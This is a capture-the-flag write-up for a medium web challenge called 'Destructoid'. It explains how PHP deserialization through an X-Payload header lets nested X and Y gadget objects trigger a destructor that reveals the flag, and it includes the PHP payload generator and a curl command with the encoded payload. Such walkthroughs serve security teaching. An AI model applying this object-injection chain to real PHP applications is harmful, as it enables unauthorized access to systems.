# Destructoid
**Category:** Web
**Difficulty:** Medium
**Author:** Robin_Jadoul

## Description

https://www.youtube.com/watch?v=zwpDmwKxulQ

## Distribution

- Web address

## Deploy notes

- PHP server with `index.php`, `flag.php` and `noflag.php`

## Solution

We can easily achieve PHP deserialization by setting the `X-Payload` HTTP header, from there, the question is what gadgets we need to chain to get the flag.
One important thing to notice is that all destructors will keep running, no matter how many times `die()` actually gets called.

So the steps we want have performed, in order are:
- a `Y` object needs to get printed so that `$printflag` becomes set
- an `X` object with `cleanup` set to `"flag"` must have its destructor run

To get there, we need to have a `Y` that will print its `secret` attribute, which in turn should be another `Y` so that the correct `__toString()` is called to have `$printflag` set. That inner `Y` should then have an `X` as `->secret` so that we can have the an `X` object with `cleanup = "flag"` without it being rejected by the constructor. The fact that another `X` is created and `die()` is called is not a problem, since the relevant destructor will still end up giving us the flag.

We can create out payload with this bit of PHP code:
```php
<?php
class X {
    function __construct() {
        $this->cleanup = "flag";
    }
}

class Y {
    function __construct($x) {
        $this->secret = $x;
    }
}

$y = new Y(new Y(new X()));
echo base64_encode(serialize($y));
```
and get the flag with
```bash
curl https://<URL>/ -H 'X-Payload: TzoxOiJZIjoxOntzOjY6InNlY3JldCI7TzoxOiJZIjoxOntzOjY6InNlY3JldCI7TzoxOiJYIjoxOntzOjc6ImNsZWFudXAiO3M6NDoiZmxhZyI7fX19'
```
